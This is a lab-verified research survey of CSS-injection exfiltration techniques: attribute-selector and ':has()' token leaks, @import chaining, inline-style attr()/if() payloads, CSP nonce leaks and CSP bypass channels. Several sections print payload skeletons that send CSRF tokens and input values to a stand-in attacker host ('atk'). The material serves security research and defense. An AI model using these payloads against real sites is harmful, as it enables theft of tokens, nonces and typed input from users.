# A1 — CSS-injection DATA EXFILTRATION techniques (primary sources + 2026 lab verification)

Compiled 2026-11-08. Every non-trivial claim has a URL next to it. `UNVERIFIED` = I could not confirm it from a primary source or test.
`LAB` = I reproduced or refuted it myself in a local harness (localhost only, no target traffic). See §0.

---

## 0. Lab harness (what "LAB" means)

- Server: `scratchpad/lab/server.py` (Python, 127.0.0.1:8766). Test pages under `/t/*` log every `/hit/*` request. Runner: `scratchpad/lab/run.sh <browser> <path>`.
- Browsers (all headless, Linux): **Chromium 154.0.8037.97**, **Google Chrome 152.0.7977.64**, **Chrome for Testing 151.0.7922.34** (inline-style test only), **Firefox 157.0.1**.
- Not tested: Safari, any mobile browser, headful (windowed) Firefox.
- Caveat: headless Firefox may delay painting differently from a windowed browser. This matters for the `@import` timing result in §2.

| LAB probe | Chromium 154 | Chrome 152 | Firefox 157 |
|---|---|---|---|
| `input[type=hidden][value^=a]{background:url()}` (direct) | no request | no request | no request |
| same selector `~ div{background:url()}` (sibling) | **fires** | **fires** | **fires** |
| `html:has(input[type=hidden][value^=a]){background:url()}` | **fires** | **fires** | **fires** |
| text input where JS sets `.value='zzz'` → `[value^=z]` | no | no | no |
| same input, initial attribute `value="abc"` → `[value^=a]` | fires | fires | fires |
| `:checked` checkbox (sibling and `:has()`), `option:checked` via `:has()` | fires | fires | fires |
| PortSwigger inline-style payload (`attr()`+`if()`+`image-set(url())`) | **blocked** | **blocked** | n/a (no `if()`) |
| Luke Jahnke string variant (`if(...: "/1"; ...)`) | **blocked** | **blocked** | n/a |
| Control: same `if()` with a literal instead of `attr()` | fires | fires | n/a |
| `background:image-set(attr(title))` | blocked | blocked | blocked |
| attr()→`if()`→`width`→`@container (width>…)`→literal `url()` | **fires (correct branch)** | **fires** | n/a (`if()` missing) |
| `attr(x type(<number>))`→`calc()`→`width`→`@container`→`url()` | **fires (leaks 4321 between 4000 and 5000)** | **fires** | **fires** |
| `@container style(--v:"1")` / `style(--n > 4000)` over attr()-derived vars | **fires; negative controls silent** | **fires** | **fires** |
| Nonce, **header** CSP: `script[nonce^=a]` | hidden | hidden | hidden |
| Nonce, **meta-only** CSP: `script[nonce^=a]` | **leaks** | **leaks** | **leaks** |
| Nonce on `<math><script nonce>` and `<svg><script nonce>`, header CSP | hidden (getAttribute → "") | hidden | hidden |
| Recursive `@import` (each response imports the next), injected in `<body>` | **level-0 rules apply at +0.01 s while child import pending** | — | **nothing applied until whole chain resolved** |
| Same, injected in `<head>` | blocked until ~+10 s (render-blocking) | — | blocked until end |
| One `<style>` per `@import`, in `<body>` | fast sheet applied at +0.01 s | — | fast sheet applied only at +6 s (when slow one returned) |

---

## 1. Attribute-selector exfiltration (CSRF tokens / input values) + "CSS keylogger"

**Lineage**
- Pepe Vila's 2019 history slide (which he says may be inaccurate) puts reading HTML attributes with CSS back to 2007–2008. He lists: about 2007, "CSK" by Gareth Heyes, David Lindsay and Eduardo Vela (sla.ckers.org); 2008, the Microsoft BlueHat talk "CSS The Sexy Assassin", which included an HTML attribute reader; also 2008, a 25c3 talk by Stefano di Paola and Alex K. Source: https://vwzq.net/slides/2019-s3_css_injection_attacks.pdf
- **Mike Gualtieri, "Stealing Data With CSS: Attack and Defense", 2018-02-06** — https://www.mike-gualtieri.com/posts/stealing-data-with-css-attack-and-defense . He also released the defensive browser extension "CSS Exfil Protection": https://github.com/mlgualtieri/CSS-Exfil-Protection (repo created 2018-02-06; the GitHub API now reports it **archived**).
- **maxchehab, "CSS-Keylogging"** — https://github.com/maxchehab/CSS-Keylogging (repo created 2018-02-20 per GitHub API). The PoC ships as a Chrome extension and targets sites built with React controlled inputs (the README cites Instagram).

**Mechanism.** CSS attribute selectors can test whether an attribute starts with (`^=`), ends with (`$=`) or contains (`*=`) a string. The attacker writes one rule per candidate character. Each rule sets a URL-fetching property, so when a rule matches, the browser requests an attacker URL that names the character. The server learns one character per round. The next round sends rules for "known prefix + every candidate". Gualtieri lists three conditions: the data must be in an attribute when the page loads, you need an element the selector can reach, and you need a property that takes a URL.

**Preconditions**
- Selectors only work in **stylesheet** contexts: a `<style>` element, an external sheet, or an `@import`ed sheet. They do **not** work inside a `style=""` attribute (see §4 for that case).
- Extracting a full token needs CSS to be re-evaluated many times. Old approach: iframe the page and reload it per character, or send the victim many links. d0nut lists the prerequisites as a long enough payload, the ability to frame the page, and external images not blocked by CSP: https://d0nut.medium.com/better-exfiltration-via-html-injection-31c72a2dae8b (archived copy read via web.archive.org). One-load alternatives are in §2 and §3.
- CSP: `background` and similar properties are checked against `img-src`, `@font-face` against `font-src`, `@import` against `style-src` (LAB, §8).

**CRITICAL nuance: the selector sees the ATTRIBUTE, not the PROPERTY**
- Typing into an input changes the DOM `value` property, not the `value` attribute. A plain `input[value$=a]` keylogger therefore sees nothing on most sites. PortSwigger's 2026 webmail research states this explicitly: https://portswigger.net/research/css-the-bomb-inside-your-inbox . **LAB:** after JS set `.value='zzz'`, `[value^=z]` never fired in any browser. The original attribute `value="abc"` still matched `[value^=a]`.
- **React (current): still syncs `value` → attribute for controlled inputs.**
  - In React **v19.3.1** (latest release, 2026-10-14), `updateInput` in `packages/react-dom-bindings/src/client/ReactDOMInput.js` sets `node.defaultValue` to the controlled value on every update. The `defaultValue` IDL attribute reflects the `value` content attribute.
  - This is gated by `disableInputAttributeSyncing`, which is `false` in `packages/shared/ReactFeatureFlags.js` and in the www and native-fb forks.
  - Sources: https://raw.githubusercontent.com/facebook/react/v19.3.1/packages/shared/ReactFeatureFlags.js , https://raw.githubusercontent.com/facebook/react/main/packages/react-dom-bindings/src/client/ReactDOMInput.js
  - React 18.3.1 did the same, except that focused `type=number` inputs synced on blur (`setDefaultValue` in react-dom 18.3.1).
  - The tracking issue "Stop syncing value attribute for controlled inputs" (#11896, opened 2017-12-20) is still **open**, and its comments cite the CSS keylogger: https://github.com/facebook/react/issues/11896
  - **⇒ The maxchehab keylogger shape still applies to React controlled inputs in 2026**, including password fields. I saw no password exception in the `updateInput` path I read. A full audit of every React input type is UNVERIFIED.
- **Vue 3 does not sync.** `runtime-dom/src/modules/props.ts` assigns `el.value` and only removes the attribute when the value is null: https://raw.githubusercontent.com/vuejs/core/main/packages/runtime-dom/src/modules/props.ts
- **Angular does not sync.** `DefaultValueAccessor.writeValue` calls `setProperty('value', …)`: https://raw.githubusercontent.com/angular/angular/main/packages/forms/src/directives/default_value_accessor.ts
- Server-rendered or prefilled values (CSRF tokens, emails, API keys in `value=""`) are attributes in every framework, so they are always exposed.

**Hidden inputs**
- `type=hidden` elements are not rendered, so their own background never loads. HackTricks notes this: https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/pentesting-web/xs-search/css-injection/README.md . **LAB:** no request in any of the three browsers.
- Workaround 1: the general sibling combinator `input[name=csrf][value^=a] ~ *`. d0nut's gist: https://gist.github.com/d0nutptr/928301bde1d2aa761d1632628ee8f24e . LAB: fires.
- Workaround 2: `:has()` on a rendered ancestor, e.g. `html:has(input[name=csrf][value^=a]){background:url(...)}`. Heyes, https://portswigger.net/research/blind-css-exfiltration . LAB: fires in all three browsers. `:has()` support per MDN BCD: Chrome 105, Firefox 121, Safari 15.4 (https://raw.githubusercontent.com/mdn/browser-compat-data/main/css/selectors/has.json).

**Payload skeleton (Gualtieri style)**
```css
input[name=csrf][value^="a"] ~ * { background:url(https://atk/p?a) }   /* one rule per char */
html:has(input[name=csrf][value^="ab"]) { --p:url(https://atk/p?ab) }   /* Heyes style: store in var */
html { background: var(--p, none) }
```
- Several rules can match the same element. Put each URL in its own custom property and list them all in one multi-layer `background`. Otherwise the cascade keeps only one. HackTricks says the same, and **LAB** reproduced the problem: my own select-option probe was silently overridden by a higher-specificity rule on the same element.

**Status in 2026: WORKS** in Chromium, Chrome and Firefox (LAB). Safari is UNVERIFIED by me, but `:has()` ships there per BCD.

**Cannot leak:** text nodes (needs the font tricks in §7 and §8); values typed by the user (except under React's sync); the `nonce` attribute under a header CSP (§5); anything inside `display:none` subtrees through that element's own background (§7). One prefix per CSS evaluation. Gualtieri works out that brute-forcing two characters at once needs hundreds of rules and three characters tens of thousands.

**Tooling:** CSS-Keylogging (above); defense extension CSS-Exfil-Protection (archived).

---

## 2. Recursive / sequential `@import` chaining (one page load, no iframes)

**Primary sources**
- **Pepe Vila (cgvwzq)** described the idea in a tweet dated **2018-08-18**: https://twitter.com/cgvwzq/status/1030838285680222208 . I took the date from the tweet's snowflake ID; I did not read the tweet itself.
  - Slides "CSS Injection Attacks", 2019: https://vwzq.net/slides/2019-s3_css_injection_attacks.pdf
  - PoC gist: https://gist.github.com/cgvwzq/6260f0f0a47c009c87b4d46ce3808231
  - Recursive scrollbar PoC: https://github.com/cgvwzq/css-scrollbar-attack (created 2018-08-20)
  - The slides name the motivation: no iframe, no navigation control, Electron apps, `X-Frame-Options`, SameSite cookies.
- **d0nut (Nathanial Lattimer), "Better Exfiltration via HTML Injection", 2019-04-11**: https://d0nut.medium.com/better-exfiltration-via-html-injection-31c72a2dae8b (Medium returns 403 to fetchers; I read the web.archive.org copy). Tool **sic**: https://github.com/d0nutptr/sic (created 2019-04-11).
- **Michał Bentkowski, "CSS data exfiltration in Firefox via a single injection point", 2020-02-12**: https://research.securitum.com/css-data-exfiltration-in-firefox-via-single-injection-point/ (now redirects; I read the web.archive.org copy). PoC: https://github.com/securitum/research/tree/master/r2020_firefox-css-data-exfil (`exploit.js`, `testbed.html`). He found it while analysing CVE-2019-17016.

**Mechanism**
- d0nut's explanation: Chrome fetches an `@import` in parallel and keeps processing the rest of the sheet. When the import arrives, Chrome splices it in and re-evaluates the stylesheet. That re-evaluation replaces the iframe reload.
- The attacker's server holds imports open (long-polling, i.e. a "blocking @import"):
  - **Sequential (sic):** the sheet contains `@import /poll?len=0`, `?len=1`, `?len=2` and so on. The server answers import N only after the leak for character N−1 arrives. Each answer is a fresh set of prefix rules.
  - **Recursive (Vila):** each response contains rules for the next character plus one new `@import` of the next stage. The server holds that next stage until the leak arrives.
- d0nut says the recursive form needs increasing specificity at each level, otherwise earlier rules win. He wrote the sequential variant partly to avoid that.

**Firefox variant (Bentkowski)**
- Firefox does not apply a stylesheet until all of its imports have loaded. Fix: give each `@import` its own `<style>` element.
- That creates a deadlock against the 6-connections-per-host limit, so the payload must be served over **HTTP/2**. He also uses two hostnames to get more than about 100 concurrent streams.
- His PoC leaked the token in about three seconds.

**Preconditions**
- The attacker's text must sit at the **start** of a stylesheet, because `@import` is only valid before other rules. d0nut's wording: control at the start of a style tag.
- CSP `style-src` must allow the attacker's origin, or you need a same-origin stylesheet primitive (§8).
- Server-side state is required. The victim keeps the page open for the duration. No framing and no extra clicks are needed.
- **LAB:** when the `<style>@import…` sits in `<head>`, Chromium 154 applied nothing until about 10 s (render-blocking), so the chain could not progress. Injected in `<body>`, level-0 rules applied immediately while the child import was still pending, so **the chain works in Chromium 154**.
- **LAB, Firefox 157 (headless):** neither nested imports nor separate `<style>`-per-import applied progressively during the initial load. Rules from the fast import only applied when the slow import resolved. This contradicts Bentkowski's 2020 result. It may be a headless artifact or a behaviour change; **UNVERIFIED in headful Firefox**. Re-test before relying on the Firefox path.

**Payload skeleton**
```html
<style>@import url(//atk/start);</style>          <!-- sic / blind-exfil kick-off (in BODY) -->
<!-- Firefox (Bentkowski): one <style> per import, HTTP/2 -->
<style>@import url(//atk/polling/S/0)</style><style>@import url(//atk/polling/S/1)</style>…
```
sic template placeholders: `{{:token:}}` and `{{:callback:}}`, e.g. `input[name=csrf][value^={{:token:}}]{background:url({{:callback:}})}` (sic README).
HackTricks shows a two-ended speed-up: test the prefix with `^=` and the suffix with `$=` in the same round.

**When repeated @import is blocked: single-stylesheet overlapping fragments**
- PortSwigger, **Alex Craig, "Smashing the token limit", 2026-10-05** (updated 2026-10-28): https://portswigger.net/research/smashing-the-token-limit
- One sheet probes many `*=` substrings at once. Fragments that report are stitched together as a graph, overlapping by n−1 characters.
- Reported numbers: about 1.33 MB of CSS for a 12-character hex token with a single candidate in roughly 99% of trials, versus about 250 MB for the earlier approach.
- Automated in **Burp AT**.

**Status 2026:** Chromium **works** (LAB). Firefox UNVERIFIED (see the LAB caveat above). Safari untested.

**Cannot leak:** text nodes (attributes only, unless combined with fonts); data on pages where you don't control the start of a sheet; values protected by a CSP that blocks attacker-origin styles.

**Tooling:** sic; Bentkowski exploit.js; cgvwzq gist; blind-css-exfiltration (§3); Burp AT skill (§2 fragment method).

---

## 3. PortSwigger "Blind CSS Exfiltration" (Gareth Heyes)

- **Published 2023-12-05, updated 2024-07-11**: https://portswigger.net/research/blind-css-exfiltration . Slides (2024-01-25): https://portswigger.net/kb/papers/blind-css-exfiltration-exfiltrate-unknown-web-pages-slides.pdf
- **Tool:** https://github.com/hackvertor/blind-css-exfiltration (Node, default port 5001, created 2023-11-24). Public demo: `@import 'https://portswigger-labs.net/blind-css-exfiltration/start'` (one exfiltration per IP).

**Mechanism.** The goal is to exfiltrate from a page whose structure you don't know.
- Every probe is written as `html:has(<element>[<attr>^="<prefix>"])`. The fetch therefore always happens on the root element: it is always rendered, rarely styled by the page, and works for hidden inputs.
- Values already found are excluded with `:not()` (`generateNotSelectors` in the server). This lets the tool walk through several elements of the same type.
- Each match writes into its own custom property (`--…s` / `--…f`). The first stage sets `html{background:var(--a,none),var(--b,none),…}` so that many simultaneous matches all fetch instead of overwriting each other.
- Stages chain recursively: each response begins with `@import url(/next?…)`, and the server waits `WAIT_TIME_MS` before answering (from `css-exfiltrator-server.js`).
- Per the article, it targets input name/value, textarea, form action and anchor href, over roughly the printable-ASCII alphabet.

**Preconditions:** a `<style>` / HTML injection with `@import` allowed by CSP; works with JS disabled; `:has()` support (Chrome 105+, Firefox 121+, Safari 15.4+, per BCD).

**Payload skeleton (author's):**
```html
<style>@import 'http://localhost:5001/start';</style>
html:has(input[name^="m"]):not(input[name="mytoken"]) { background:url(/m) }
input[value^="a"]{ --starts-with-a:url(/collect) }  input{ background:var(--starts-with-a,none) }
```

**Status 2026:** the selector part (`:has()` on hidden inputs) works in all three browsers (LAB). The chaining part depends on §2: works in Chromium; Firefox questionable (LAB caveat).

**Cannot leak:** text nodes; NUL or newline characters (per the article); anything when `@import` to the attacker host is blocked.

---

## 4. PortSwigger "Inline Style Exfiltration" (attr() + if() in `style=""`) — and attr() TAINTING

**Source.** **Gareth Heyes, 2025-08-26**: https://portswigger.net/research/inline-style-exfiltration
- PoC page: https://portswigger-labs.net/inline-style-exfiltration-ff1072wu/test.php
- Burp Custom Action: https://github.com/PortSwigger/bambdas/blob/main/CustomAction/InlineStyleAttributeStealer.bambda

**Mechanism**
- With only a `style` attribute there are no selectors. The payload instead:
  1. copies an attribute of the **same element** into a custom property with `attr()`;
  2. compares it against candidate strings using nested `if(style(--val:"x"): …; else: …)`;
  3. feeds the chosen branch, a `url(...)`, into `background:image-set(var(--steal))`.
- Each candidate value maps to its own URL, so the server learns which branch was taken.
- String comparisons need **double quotes**.
- Later update credited to Luke Jahnke: a plain string works in `image-set()` without `url()`.
- The article says only Chromium supported it at the time.

**Payload skeleton (author's):**
```html
<div style='--val:attr(title);--steal:if(style(--val:"1"): url(/1); else: url(/2));background:image-set(var(--steal))' title=1>
<!-- Jahnke variant -->  --steal:if(style(--val:"1"): "/1"; else: "/2")
```

**Preconditions:** injection into a `style` attribute on an element that **carries the target attribute**. `attr()` reads only the same element. Needs `if()` (Chrome 137+, not in Firefox or Safari per BCD: https://raw.githubusercontent.com/mdn/browser-compat-data/main/css/types/if.json) and typed/advanced `attr()` (Chrome 133+, Firefox 155+, Safari preview per BCD). Practical only for small, enumerable value sets.

**The tainting rule (spec)**
- CSS Values 5, §8.7.2 "Security" (Editor's Draft dated 6 Nov 2026): https://drafts.csswg.org/css-values-5/#attr-security
- Everything `attr()` produces is **attr()-tainted**, and so is any function that contains a tainted value.
- The **substitution value of any arbitrary-substitution function** (`var()`, `if()`, …) is tainted as a whole if a tainted value was involved in producing it. This covers registered custom properties too.
- Using a tainted value **as or in a `<url>`** makes the declaration invalid at computed-value time. That includes `image-set()` and laundering through `string()` or custom properties.
- The spec explicitly allows `attr()` for non-URL uses.
- MDN says the same (`url(attr())` and `image-set(attr())` don't work): https://developer.mozilla.org/en-US/docs/Web/CSS/attr

**Chromium implementation history (WPT commits authored by Chromium engineers)**

From https://api.github.com/repos/web-platform-tests/wpt/commits?path=css/css-values/attr-security.html :

| Date | Change |
|---|---|
| 2024-09-09 | "Implement attr() tainting" |
| 2024-09-23 | taint sticks through registered custom properties |
| 2024-11-29 | whole-value tainting for custom properties |
| 2025-02-10 | "Ensure that attr-taint carries through if()" |
| 2025-02-14 | "…carries through if() condition" (Chromium CL 6252624, crbug 393698480) |
| 2025-06-20 | taint through `if()` style ranges |
| 2026-05-04 | `if()` tests moved to `attr-security-if.html` |

- That test file checks, for example, `image-set(if(style(--condition-val: attr(data-foo type(*))): url(...)))` → `none`: https://raw.githubusercontent.com/web-platform-tests/wpt/master/css/css-values/attr-security-if.html
- **wpt.fyi stable run 2026-11-08** (`attr-security-if.html`): Chrome 157.0.8103.38 **14/14**, Firefox 159.0.1 11/14, Safari 27.2 11/14. `if-conditionals.html`: Chrome 199/203, Firefox 0/203, Safari 0/203, so `if()` is still Chrome-only. Source: https://wpt.fyi/api/runs?label=master&label=stable and the linked `summary_v2.json.gz`.

**LAB verdict — does the technique work in current Chrome? NO.**
- In Chrome for Testing 151, Chrome 152 and Chromium 154, these were all **blocked**: the original payload (A), the Jahnke string variant (B), the chained `data-uid` variant (E), `attr()` directly inside the `if()` condition (F), and plain `background-image:var(--steal)` (G).
- Only the control fired: the same `if()` with a literal `--val:"1"` (C).
- Exactly which Chrome version first blocked the article's form (attr() via an **unregistered** custom property queried with `style()`) is **UNVERIFIED**. It was working at publication (2025-08-26) and is blocked from 151 onward in my tests.
- Related: Chromium issue 537109293, "Bypass of CSS attr() security taint via CSS Animations on registered custom properties": https://issues.chromium.org/issues/537109293 . It is behind a login wall; details are known only from a search snippet, so **UNVERIFIED**.

**What still works (LAB). Taint is value-level only, and it does not stop rule selection or layout.**
These all need a real **stylesheet** (at-rules), not just `style=""`:
1. `attr()` → `if()` → `width` → `@container (width > N)` → **literal** `url()`. Correct branch fired, negative control silent, in Chromium and Chrome.
2. `attr(data-uid type(<number>))` → `calc(* 1px)` → `width`, then a ladder of `@container (width >= N)` rules. Leaked "between 4000 and 5000" for `4321` in **all three browsers** in one load, with no `@import` chain.
3. `@container style(--v:"1")` and `@container style(--n > 4000)` over attr()-derived custom properties select rules with literal URLs, in **all three browsers**.

The CSSWG considered the range-query speed-up and closed it. Issue #12410 was closed as "not a (new) security issue" (tabatkins, 2025-08-05) because attribute selectors already allow it: https://github.com/w3c/csswg-drafts/issues/12410 . Practical upshot: **inline-style-only network exfil is dead in tested browsers. In a stylesheet injection, `attr()` adds one-shot numeric leaks** (e.g. digit-wise with `mod()`, which I did not test).

**Cannot leak:** attributes of other elements (same-element only); large or high-entropy values (brute force grows with the number of candidates).

---

## 5. CSP nonce hiding (and the gaps)

**Spec / origin**
- WHATWG HTML issue #2369, "Consider hiding `nonce` content attributes", opened by **Mike West 2017-02-17**, closed 2017-11-22: https://github.com/whatwg/html/issues/2369 . The threat it names is exactly `script[nonce^=…]{background:url()}`.
- HTML Standard §2.5.6 "Nonce attributes": https://html.spec.whatwg.org/multipage/urls-and-fetching.html#nonce-attributes
  - The nonce moves into an internal slot (`[[CryptographicNonce]]`) exposed only via `element.nonce`.
  - When an element including **HTMLOrSVGOrMathMLElement** becomes connected, **and the document's CSP list contains a header-delivered policy**, the content attribute is set to `""`.
- The MDN compat box shown in the spec for `HTMLElement.nonce`: Chrome 61, Firefox 75, Safari 10 (the box marks Safari with a partial-support icon).

**Bypasses / gaps**
1. **Meta-only CSP → no hiding at all.** By spec, hiding only happens when a header policy exists.
   - **LAB:** `script[nonce^=a]` leaked in all three browsers with a `<meta http-equiv>`-only CSP. With a header CSP the attribute was `""`; presence (`[nonce]`) and `[nonce=""]` still match, which is only a boolean.
   - The `<meta http-equiv=CSP content="…'nonce-X'…">` element itself carries the nonce in `content`, readable by `meta[content*=…]`. LAB confirmed via `html:has(meta[content*="nonce-abc"])`. Discussed in w3c/webappsec-csp #291 (2018-01-31, still open, treated as editorial): https://github.com/w3c/webappsec-csp/issues/291
   - Applied exploitation (leak the meta-CSP nonce with `*=` triplets, then reuse the page from disk cache via bfcache failure): Jorian Woltjer, https://jorianwoltjer.com/blog/p/research/nonce-csp-bypass-using-disk-cache (publication date UNVERIFIED). PoC gist: https://gist.github.com/JorianWoltjer/e6c7726be8c35f33b39469ed9ae2f75f
2. **Nonce copies in other attributes.** Rails' `csp_meta_tag` emits `<meta name="csp-nonce" content="…">`, which is fully selector-readable. Rails issue #51580 (opened 2024-04-16, reopened 2026-09-14, open): https://github.com/rails/rails/issues/51580 . **Generic hunting rule:** grep the page for the nonce value appearing in any non-`nonce` attribute (`data-*`, meta `content`, etc.).
3. **MathML dangling-markup trick** (Jorian Woltjer, 2025-10-05): https://lab.ctbb.show/research/leaking-csp-nonces-css-mathml . Dangle `<math>` so the page's nonced `<script>` is parsed in the MathML namespace, where hiding was not applied at the time. The author himself rated it of limited real-world use.
   - **LAB (Nov 2026): NOT reproducible.** Under a header CSP, `<math><script nonce>` and `<svg><script nonce>` both returned `getAttribute('nonce') === ""`, and `math:has(script[nonce^=a])` did not match, in Chromium 154, Chrome 152 and Firefox 157.
   - So it looks fixed. Fix version **UNVERIFIED**.

**Status 2026:** nonce hiding is solid under header CSP in the tested engines, including SVG and MathML. **Meta-delivered CSP and nonce copies in other attributes remain leakable.**

---

## 6. `:has()`-based techniques (state, structure, booleans)

- **Hidden element leak via ancestor:** `html:has(input[type=hidden][value^=x])` (Heyes 2023; LAB fires).
- **Structure discovery / multiple elements:** `:has()` + `:not()` enumeration (Heyes 2023).
- **Form state:** `:checked` matches checked checkboxes, radios and selected `<option>`s. These are live state, not attributes, so they reflect user changes.
  - LAB: `#cb:checked ~ div`, `body:has(#cb:checked)` and `body:has(option[value=b]:checked)` fire in all three browsers.
  - PortSwigger 2026 turned this into a **select-based keylogger**: keyboard type-ahead changes the selected option, detected with `:has(option[label=a]:checked)` or `option+option:checked` chains.
  - A Firefox-specific trick (moving the focused `<select>` off-screen with a 0.5 ms animation) resets type-ahead for near-real-time capture. They disguise the select with `appearance:none; -webkit-text-security:disc`.
  - Source: https://portswigger.net/research/css-the-bomb-inside-your-inbox (2026-08-06, Black Hat USA 2026).
- **Existence booleans (XS-leak style):** `html:has(.admin-panel){background:url(//atk/is-admin)}`. Also `:empty` (example in HackTricks citing the bi0sCTF 2022 Emo-Locker writeup: https://github.com/b14d35/CTF-Writeups/tree/master/bi0sCTF%202022/Emo-Locker).
- **Text presence via Scroll-to-Text-Fragment + `:target::before{content:url()}`:** SECFORCE, https://www.secforce.com/blog/new-technique-of-stealing-data-using-css-and-scroll-to-text-fragment-feature/ (not fetched directly; HackTricks summarises the constraints as top-level only, user-activation required, word-level matching). Treat those constraints as **UNVERIFIED** from the primary source.
- **Limits:** `:has()` cannot read text-node content; it reads structure, attributes and pseudo-class state only.

---

## 7. Which properties fire requests, and when (LAB matrix, all three browsers identical)

Tested on a 30×30 element. ✔ = request sent.

| Property | visible | `visibility:hidden` | `opacity:0` | `display:none` (self) | inside `display:none` parent |
|---|---|---|---|---|---|
| `background-image:url()` | ✔ | ✔ | ✔ | ✘ | ✘ |
| `background-image:image-set("str" 1x)` | ✔ | ✔ | ✔ | ✘ | ✘ |
| `list-style-image` (with `display:list-item`) | ✔ | ✔ | ✔ | ✘ | ✘ |
| `border-image-source` (with border width/style) | ✔ | ✔ | ✔ | ✘ | ✘ |
| `cursor:url(),auto` (**no hover needed**) | ✔ | ✔ | ✔ | ✘ | ✘ |
| `mask-image` / `-webkit-mask-image` | ✔ | ✔ | ✔ | ✘ | ✘ |
| `shape-outside:url()` (float) | ✔ | ✔ | ✔ | ✘ | ✘ |
| `filter:url(ext.svg#f)` | ✔ | ✔ | ✔ | ✘ | ✘ |
| `clip-path:url(ext.svg#c)` | ✔ | ✔ | ✔ | ✘ | ✘ |
| `::before{content:url()}` | ✔ | – | – | ✘ | – |
| `content:url()` on the element | ✔ | – | – | – | – |
| `@font-face src` | ✔ only if text uses the font | | | ✘ when using element is `display:none` | |
| `@font-face` with `unicode-range` | ✔ only for ranges whose characters are present (A fetched, Z not) | | | | |
| `@import` | ✔ always | | | | |

- **Rule of thumb:** to leak from something that is `display:none` (hidden inputs, `<script>`, `<template>`-like content), make a **rendered** sibling or ancestor fetch (`~`, `+`, `:has()`), or give the target `display:block` if your CSS can override it (e.g. `script{display:block}` in Vila's slides).
- Lazy/eager: in headless runs, every image-type property above fetched at first render. Cursor did not wait for hover.
- Other sinks named in PortSwigger 2026 (not LAB-tested): `-webkit-image-set()` and `sourceMappingURL` comments (whether the latter fetches without DevTools open is UNVERIFIED).
- **Cannot leak:** anything that never renders; text content (except via the font tricks: unicode-range by Masato Kinugawa 2015, https://mksben.l0.cm/2015/10/css-based-attack-abusing-unicode-range.html, Chromium issue 543078 WontFix; ligature/scrollbar by Bentkowski 2017, https://sekurak.pl/wykradanie-danych-w-swietnym-stylu-czyli-jak-wykorzystac-css-y-do-atakow-na-webaplikacje/; Fontleak by Dragos Albastroiu, 2025-04-16, https://adragos.ro/fontleak/, which claims latest Chrome, Firefox and Safari).

---

## 8. Exfiltration when CSP blocks external images

**Which directive governs what (LAB, Chromium 154 and Firefox 157 agree)**
- With `img-src 'none'`: **all** image-type sinks above were blocked, including `filter`/`clip-path` external SVG references and `image-set`.
- `@font-face` still fetched (**font-src**) and `@import` still fetched (**style-src**).
- With `font-src 'none'` as well, only `@import` remained. With `default-src 'none'; style-src 'unsafe-inline'`, nothing fetched.
- ⇒ **Font channel:** if `font-src`/`default-src` is looser than `img-src`, use `@font-face{font-family:x;src:url(//atk/a)}` plus `input[value^=a]{font-family:x}`. The element must render text. Documented by Jorian Woltjer: https://book.jorianwoltjer.com/web/client-side/css-injection

**Redirects don't escape a host allowlist**
- CSP3 matches the request's current URL **and redirect count**. The host must match on every hop; only the **path** check is skipped after a redirect.
- So an open redirect on an allow-listed host can bypass path restrictions, but cannot reach an unlisted host.
- Source: https://w3c.github.io/webappsec-csp/ §6.7.2.5–6.7.2.8.

**Allow-listed analytics hosts**
- HackerOne #199779, "Google Analytics could be used as CSP bypass for data exfiltration on hackerone.com".
  - Reporter `aaron_costello`, filed 2017-01-19, disclosed 2017-03-26, resolved, low severity, bounty awarded (amount not public): https://hackerone.com/reports/199779 (read via its public `.json`).
  - The vector was a **dangling `<img>`** to `www.google-analytics.com/collect?...&tid=UA-…&ea=<captured>`, allowed by `img-src … www.google-analytics.com`. Not CSS, but CSS `url()` is checked against the same `img-src`.
- Detectify writeup, Linus Särud, 2018-01-19: https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- **Reality check 2026:** standard Universal Analytics stopped processing hits on **2023-07-01**: https://support.google.com/analytics/answer/11583528 . So the `tid=UA-…` collect payloads from these writeups no longer land anywhere.
- A GA4 (`/g/collect`, `G-` IDs) GET-image equivalent is **UNVERIFIED**.
- The general lesson still holds: any allow-listed host that records attacker-readable request URLs is an exfil sink.

**Same-origin options (`'self'` only)**
- Upload a CSS file.
- Quirks-mode loading of a `text/html` page as CSS, which needs a 2xx response, no `nosniff`, and a quirks-mode document. Also path-relative stylesheet import (RPO/PRSSI). Sources: Jorian's book above; https://portswigger.net/research/detecting-and-exploiting-path-relative-stylesheet-import-prssi-vulnerabilities

**No-network XS-leaks (CSS makes no outbound request)**
- **Connection-pool counting** under `default-src 'self'`: Salvatore Abello, 2025-02-27, TRX CTF "Keeper": https://salvatore-abello.github.io/posts/css-exfiltration-under-default-src-self/
- **Tab-crash oracle:** a crash triggered conditionally by a selector, detected cross-site through same-site process sharing or `history.length`. Chromium issues 382086298 and 435225409 per Jorian's x3CTF write-up: https://jorianwoltjer.com/blog/p/ctf/x3ctf-blogdog-new-css-injection-xs-leak#xs-leak-using-process-crashing . These are browser bugs, so availability is time-limited.
- **Frame counting** (`window.length`, toggling `display:none` on `<object>`/`<iframe>`): https://xsleaks.dev/docs/attacks/frame-counting/ . **Frame-name probing:** terjanq's justCTF solution, https://gist.github.com/terjanq/3e866293610aa6c5629df4353e5d87d9
- **Text nodes without fonts:** pspaul, "Bench Press", 2024-10-20, Hack.lu CTF 2024. It uses animation timelines and height measurement; its table of contents notes "Chrome-only (For Now)": https://blog.pspaul.de/posts/bench-press-leaking-text-nodes-with-css/
- **Error-based XS-Search** (`@font-face`+`unicode-range` on `<object>` fallback text): terjanq PoC per HackTricks, https://twitter.com/terjanq/status/1180477124861407234 (not fetched).
- **DNS prefetch:** I found no primary source for a CSS-only DNS-prefetch exfil. `<link rel=dns-prefetch>` needs HTML injection, not CSS. **UNVERIFIED / not realistic from CSS alone.**

---

## 9. CSS in SVG `<style>` and in e-mail

**SVG (LAB, all three browsers)**
- `<svg><style>` inline in an HTML page is a document-wide stylesheet. Its selectors matched an HTML hidden input's sibling and fetched (S1).
- SVG loaded as `<img src=x.svg>` made **no** requests: its `@import`, `fill:url()`, `filter:url()` and `<image href>` all stayed silent (S2). This is the secure static image mode, so it is useless for exfil.
- An SVG opened as a **top-level document** behaved like a page: `@import` and `background:url()` both fetched (S3). Relevant for uploaded-SVG hosting on a sensitive origin.
